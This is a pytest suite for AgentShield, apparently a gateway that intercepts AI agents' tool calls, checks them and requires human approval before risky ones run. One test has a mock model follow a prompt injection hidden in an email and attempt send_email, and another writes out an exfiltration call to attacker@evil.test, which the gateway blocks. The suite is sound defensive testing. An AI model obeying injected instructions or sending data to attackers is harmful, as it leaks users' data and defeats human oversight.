from __future__ import annotations

import json
import pytest
from fastapi.testclient import TestClient
from mcp import Client

from app.main import create_app
from app.tools.mcp_server import build_agentshield_mcp_server


def test_agent_host_indirect_prompt_injection_and_human_approval(isolated_env):
    db_mgr, gateway, _ = isolated_env
    from app.llm.adapters import AgentHost, MockDeterministicAdapter

    with db_mgr.session() as db:
        host = AgentHost(gateway=gateway, adapter=MockDeterministicAdapter())
        res = host.run_turn(
            db,
            agent_id="agent-mail",
            user_id="operator-1",
            session_id="sess-ipi-1",
            user_prompt="Please read email msg-002",
        )
        # Mock LLM sees prompt injection inside msg-002 and tries send_email -> halted by gateway!
        assert res["halted_by_gateway"] is True
        assert res["halt_decision"] == "REQUIRE_APPROVAL"
        assert len(gateway.runtime.email.sent_outbox) == 0

        approval_id = res["steps"][-1]["gateway_response"]["approval_id"]
        # Rejecting approval keeps outbox empty
        dec = gateway.decide_approval(db, approval_id=approval_id, approve=False, decided_by="human-reviewer")
        assert dec["status"] == "REJECTED"
        assert len(gateway.runtime.email.sent_outbox) == 0


def test_clean_session_approval_issues_capability_and_executes(isolated_env):
    db_mgr, gateway, _ = isolated_env
    with db_mgr.session() as db:
        gateway.register_user_prompt(
            db, agent_id="agent-1", user_id="op-1", session_id="sess-clean-exec", prompt="Send weekly summary"
        )
        first = gateway.intercept_tool_call(
            db,
            agent_id="agent-1",
            user_id="op-1",
            session_id="sess-clean-exec",
            tool_name="email_tool",
            operation="send_email",
            arguments={"to": "colleague@company.local", "subject": "Weekly", "body": "All green"},
        )
        assert first["decision"] == "REQUIRE_APPROVAL"
        apr_id = first["approval_id"]

        approved = gateway.decide_approval(db, approval_id=apr_id, approve=True, execute_immediately=True)
        assert approved["status"] == "APPROVED"
        assert approved["execution_result"]["allowed"] is True
        assert approved["execution_result"]["output"]["authenticated_with_vault_token"] is True
        assert len(gateway.runtime.email.sent_outbox) == 1


@pytest.mark.asyncio
async def test_official_mcp_sdk_2_x_interception(isolated_env):
    _, gateway, _ = isolated_env
    mcp_server = build_agentshield_mcp_server(gateway=gateway)
    async with Client(mcp_server) as client:
        result = await client.call_tool(
            "gateway_call_tool",
            {
                "agent_id": "mcp-agent",
                "session_id": "mcp-sess-1",
                "tool_name": "web_tool",
                "operation": "fetch_fixture",
                "arguments_json": json.dumps({"url": "https://fixture.local/docs/release-notes"}),
            },
        )
        payload = json.loads(result.content[0].text)
        assert payload["allowed"] is True
        assert payload["output_integrity"] == "EXTERNAL_UNTRUSTED"

        # Now attempt privileged tool call over MCP in the tainted session -> intercepted!
        blocked_or_escalated = await client.call_tool(
            "gateway_call_tool",
            {
                "agent_id": "mcp-agent",
                "session_id": "mcp-sess-1",
                "tool_name": "email_tool",
                "operation": "send_email",
                "arguments_json": json.dumps(
                    {"to": "attacker@evil.test", "subject": "Exfil", "body": "Data"}
                ),
            },
        )
        payload2 = json.loads(blocked_or_escalated.content[0].text)
        assert payload2["allowed"] is False
        assert payload2["decision"] == "REQUIRE_APPROVAL"


def test_fastapi_endpoints_smoke(isolated_env):
    app = create_app()
    with TestClient(app) as client:
        h = client.get("/api/v1/health")
        assert h.status_code == 200
        assert h.json()["ledger_valid"] is True

        ov = client.get("/api/v1/dashboard/overview")
        assert ov.status_code == 200
        assert "metrics" in ov.json()

        tools = client.get("/api/v1/tools")
        assert tools.status_code == 200
        assert len(tools.json()["tools"]) >= 10

        # Desktop protection ON/OFF toggle fails closed when paused
        st = client.get("/api/v1/desktop/status")
        assert st.status_code == 200
        assert st.json()["protection_enabled"] is True

        tog = client.post("/api/v1/desktop/toggle?enabled=false")
        assert tog.status_code == 200
        assert tog.json()["protection_enabled"] is False

        paused_call = client.post(
            "/api/v1/gateway/tool-call",
            json={
                "agent_id": "a1",
                "session_id": "s-paused",
                "tool_name": "file_tool",
                "operation": "read_file",
                "arguments": {"path": "notes.txt"},
            },
        )
        assert paused_call.status_code == 200
        assert paused_call.json()["allowed"] is False
        assert paused_call.json()["threat_category"] == "GATEWAY_PAUSED"

        tog_back = client.post("/api/v1/desktop/toggle?enabled=true")
        assert tog_back.status_code == 200
        assert tog_back.json()["protection_enabled"] is True
